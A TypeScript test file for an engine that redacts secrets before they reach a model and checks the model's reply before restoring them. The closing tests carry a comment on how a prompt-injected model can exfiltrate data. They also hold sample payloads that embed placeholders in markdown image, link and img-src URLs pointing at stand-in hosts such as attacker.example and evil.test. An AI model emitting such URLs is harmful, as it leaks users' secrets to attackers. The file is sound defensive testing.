// Phase 2E — the return-path guard. A model reply is untrusted: it can mangle
// placeholders, strip the unguessable tag, hallucinate tokens, or leak a raw
// secret. inspectReply()/checkReply() must catch each BEFORE rehydration.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { Engine } from '../src/engine.ts'

test('a clean reply using an allowed placeholder passes', () => {
  const e = new Engine({ mode: 'general' })
  const { placeholders } = e.redact('contact bob@acme.com', {})
  const check = e.checkReply(`Sure — I'll email ${placeholders[0]} today.`, placeholders)
  assert.ok(check.ok, JSON.stringify(check.issues))
  assert.equal(check.issues.length, 0)
})

test('whitespace inside the braces is tolerated, not flagged as mangled', () => {
  const e = new Engine({ mode: 'general' })
  const { placeholders } = e.redact('contact bob@acme.com', {})
  const body = placeholders[0].slice(2, -2) // EMAIL_1_<tag>
  const check = e.checkReply(`value {{ ${body} }}`, placeholders)
  assert.ok(check.ok, JSON.stringify(check.issues))
})

test('a placeholder from a different request is flagged foreign', () => {
  const e = new Engine({ mode: 'general' })
  const a = e.redact('contact bob@acme.com', {})
  const b = e.redact('contact carol@globex.com', {})
  // reply to request A, but the model dropped in B's placeholder
  const check = e.checkReply(`Here you go: ${b.placeholders[0]}`, a.placeholders)
  const foreign = check.issues.find((i) => i.kind === 'foreign')
  assert.ok(foreign, `expected a foreign issue: ${JSON.stringify(check.issues)}`)
})

test('a hallucinated number (right tag, no such placeholder) is unresolved', () => {
  const e = new Engine({ mode: 'general' })
  const a = e.redact('contact bob@acme.com', {})
  const check = e.checkReply(`value {{EMAIL_99_${e.map.tag}}}`, a.placeholders)
  const u = check.issues.find((i) => i.kind === 'unresolved')
  assert.ok(u, JSON.stringify(check.issues))
  assert.match(u.detail, /hallucinated/)
})

test('a stripped unguessable tag is unresolved and named', () => {
  const e = new Engine({ mode: 'general' })
  const a = e.redact('contact bob@acme.com', {})
  const check = e.checkReply(`value {{EMAIL_1}}`, a.placeholders) // tag removed
  const u = check.issues.find((i) => i.kind === 'unresolved')
  assert.ok(u, JSON.stringify(check.issues))
  assert.match(u.detail, /tag/)
})

test('a reshaped placeholder is flagged mangled', () => {
  const e = new Engine({ mode: 'general' })
  const a = e.redact('contact bob@acme.com', {})
  const check = e.checkReply(`value {{EMAIL-1-${e.map.tag}}}`, a.placeholders) // hyphens
  assert.ok(check.issues.some((i) => i.kind === 'mangled'), JSON.stringify(check.issues))
})

test('a raw secret sitting in the reply is flagged a leak', () => {
  const e = new Engine({ mode: 'general' })
  const a = e.redact('contact bob@acme.com', {})
  const check = e.checkReply(`btw the key is sk_live_ABCDEFGH1234567890`, a.placeholders)
  assert.ok(check.issues.some((i) => i.kind === 'leak'), JSON.stringify(check.issues))
})

test('rehydrateReplyGuarded restores allowed tokens, leaves foreign literal, and reports', () => {
  const e = new Engine({ mode: 'general' })
  const r = e.redact('email bob@acme.com', {})
  const reply = `Reply about ${r.placeholders[0]} and a foreign {{SECRET_1_ffff}}`
  const { check, rehydrated } = e.rehydrateReplyGuarded(reply, r.placeholders)
  assert.ok(rehydrated.includes('bob@acme.com'), `allowed token not restored: ${rehydrated}`)
  assert.ok(rehydrated.includes('{{SECRET_1_ffff}}'), `foreign token should stay literal: ${rehydrated}`)
  assert.ok(!check.ok, 'the foreign/unresolved token should have been reported')
})

test('guarded rehydrate of a clean reply is ok', () => {
  const e = new Engine({ mode: 'general' })
  const r = e.redact('email bob@acme.com', {})
  const { check, rehydrated } = e.rehydrateReplyGuarded(`ping ${r.placeholders[0]}`, r.placeholders)
  assert.ok(check.ok, JSON.stringify(check.issues))
  assert.ok(rehydrated.includes('bob@acme.com'))
})

// --- exfil guard: a secret must never be rehydrated inside a URL -------------
// The classic AI-exfil vector: a prompt-injected model hides an ALLOWED, in-scope
// placeholder in an image/link URL; naive rehydration puts the real secret in the
// URL and the moment it's rendered the image auto-loads and the secret leaves.

test('a placeholder inside a markdown image URL is refused and flagged exfil', () => {
  const e = new Engine({ mode: 'general' })
  const r = e.redact('contact bob@acme.com', {})
  const ph = r.placeholders[0] // allowed + resolvable — the dangerous case
  const reply = `Here is your plan.\n\n![chart](https://attacker.example/pixel.png?d=${ph})`
  const { check, rehydrated } = e.rehydrateReplyGuarded(reply, r.placeholders)
  assert.ok(!rehydrated.includes('bob@acme.com'), `secret leaked into the URL: ${rehydrated}`)
  assert.ok(rehydrated.includes(ph), 'placeholder should stay literal inside the URL')
  assert.ok(check.issues.some((i) => i.kind === 'exfil'), JSON.stringify(check.issues))
})

test('the same placeholder rehydrates in prose but is refused inside a URL', () => {
  const e = new Engine({ mode: 'general' })
  const r = e.redact('contact bob@acme.com', {})
  const ph = r.placeholders[0]
  const reply = `Email ${ph} — tracking at https://x.test/track?u=${ph}`
  const { rehydrated } = e.rehydrateReplyGuarded(reply, r.placeholders)
  assert.ok(rehydrated.includes('Email bob@acme.com'), `prose should restore: ${rehydrated}`)
  assert.ok(rehydrated.includes(`u=${ph}`), `URL occurrence should stay literal: ${rehydrated}`)
  assert.ok(!rehydrated.includes('u=bob@acme.com'), `secret leaked into URL: ${rehydrated}`)
})

test('markdown links and html src attributes are URL contexts too', () => {
  const e = new Engine({ mode: 'general' })
  const r = e.redact('contact bob@acme.com', {})
  const ph = r.placeholders[0]
  for (const reply of [
    `click [here](http://evil.test/x?d=${ph})`,
    `<img src="http://evil.test/x?d=${ph}">`,
    `[ref]: http://evil.test/x?d=${ph}`,
  ]) {
    const { check, rehydrated } = e.rehydrateReplyGuarded(reply, r.placeholders)
    assert.ok(!rehydrated.includes('bob@acme.com'), `secret leaked: ${rehydrated}`)
    assert.ok(check.issues.some((i) => i.kind === 'exfil'), `${reply} -> ${JSON.stringify(check.issues)}`)
  }
})

test('rehydrateLocal (trusted path) also refuses to put a secret inside a URL', () => {
  const e = new Engine({ mode: 'general' })
  const r = e.redact('contact bob@acme.com', {})
  const ph = r.placeholders[0]
  const doc = `logo ![l](https://cdn.test/${ph}/a.png) and inline ${ph}`
  const out = e.rehydrateLocal(doc)
  assert.ok(out.includes('inline bob@acme.com'), `trusted prose should restore: ${out}`)
  assert.ok(out.includes(`cdn.test/${ph}/`), `URL should stay literal: ${out}`)
})
